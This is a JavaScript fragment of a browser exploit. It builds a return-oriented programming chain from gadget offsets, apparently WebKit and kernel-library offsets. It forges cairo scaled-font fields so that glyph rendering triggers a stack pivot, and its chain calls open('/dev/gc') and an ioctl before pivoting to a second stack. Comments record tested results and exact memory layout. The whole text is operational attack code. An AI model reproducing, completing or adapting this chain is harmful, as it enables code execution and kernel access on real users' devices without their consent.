//#region Constants
const ROP_REQUIRED_OFFSETS = [
  'wk_pop_rdi_ret',
  'wk_pop_rsi_ret',
  'wk_pop_rdx_ret',
  'wk_pop_rcx_ret',
  'wk_store_rax_ret',
  'wk_load_rax_rdi_ret',
  'wk_ret',
  'wk_errno_got',
  'lk_errno',
  'add_rax_rcx_ret',
  'push_rax_ret',
  'lk_open',
  'lk_ioctl',
  'wk_pop_rdx_ret',
  'wk_pop_rax_ret',
  'wk_pop_r14_ret',
  'wk_leave_ret',
  'jmp_rcx',
  'wk_pivot',
];
//#endregion
//#region ROP
function requireOffsets(offsets, keys) {
  for (const key of keys) {
    if (typeof offsets[key] !== 'number') fail('Missing offset: ' + key);
  }
}

// Part 1 sits at U+sf (0x004) and must stop before the FontRanges struct at
// 0x14c (qword index 41). It ends by pivoting with wk_pivot (mov rsp, rdi; ret)
// to the second stack at U+0x2a4. rbp is not touched, so the tail can still
// return cleanly. The tail (7 qwords) is returned separately and placed at
// U+0x2a4 by buildFinalChunkBytes.
function buildRopQwords(moduleBase, chunkBase, requestAddr) {
  const LAYOUT = activeLayout();
  const OFFSETS = activeOffsets();
  requireOffsets(OFFSETS, ROP_REQUIRED_OFFSETS);
  const m = BigInt(moduleBase);
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const q = [];
  const P = (x) => q.push(BigInt.asUintN(64, BigInt(x)));
  const G = (rva) => m + BigInt(rva);
  const COMPUTE = (rva) => {
    P(G(OFFSETS.wk_pop_rdi_ret));
    P(G(OFFSETS.wk_errno_got));
    P(G(OFFSETS.wk_load_rax_rdi_ret));
    P(G(OFFSETS.wk_pop_rcx_ret));
    P(BigInt(rva) - BigInt(OFFSETS.lk_errno));
    P(G(OFFSETS.add_rax_rcx_ret));
  };
  const ARG = (reg, val) => {
    P(G(OFFSETS[reg]));
    P(val);
  };

  // Keep the original 3-qword start. Bytes 0x00c..0x013 are the fake
  // cairo scaled font status/ref_count fields and must stay 0, or
  // cairo_scaled_font_glyph_extents returns early and never pivots.
  P(G(OFFSETS.wk_pop_rax_ret));
  P(0n);
  P(G(OFFSETS.wk_ret));

  // call 1: open("/dev/gc", O_RDWR). Known good: returns fd 5 on 14.42.
  // No store needed; the ioctl below uses fd 5 directly.
  COMPUTE(OFFSETS.lk_open);
  ARG('wk_pop_rdi_ret', U + BigInt(LAYOUT.objects.path));
  ARG('wk_pop_rsi_ret', 2n);
  P(G(OFFSETS.push_rax_ret));

  // shift parity so the next call starts on an odd qword
  P(G(OFFSETS.wk_ret));

  // call 2: ioctl(5, 0xc0848119, argbuf) -> r2. Safe LOD probe args
  // {0x10001, 0x1020, 0, 0} at argbuf. Expected result: 0.
  COMPUTE(OFFSETS.lk_ioctl);
  ARG('wk_pop_rdi_ret', 5n);
  ARG('wk_pop_rsi_ret', 0xc0848119n);
  ARG('wk_pop_rdx_ret', U + BigInt(LAYOUT.objects.argbuf));
  P(G(OFFSETS.push_rax_ret));
  ARG('wk_pop_rdi_ret', U + BigInt(LAYOUT.objects.r2));
  P(G(OFFSETS.wk_store_rax_ret));

  while (q.length < 38) P(G(OFFSETS.wk_ret));

  // bridge: pivot rsp to U+0x2a4 (second stack, holds the tail)
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(U + BigInt(LAYOUT.objects.p2));
  P(G(OFFSETS.wk_pivot));
  if (q.length !== 41) fail('Unexpected ROP part 1 length: ' + q.length);

  const tail = [];
  const T = (x) => tail.push(BigInt.asUintN(64, BigInt(x)));
  T(G(OFFSETS.wk_pop_r14_ret));
  T(U + BigInt(LAYOUT.objects.sf));
  T(G(OFFSETS.wk_pop_rcx_ret));
  T(G(OFFSETS.wk_leave_ret));
  T(G(OFFSETS.wk_pop_rax_ret));
  T(100n);
  T(G(OFFSETS.jmp_rcx));

  return { q, tail, chainBytes: (q.length + tail.length) * 8 };
}
//#endregion
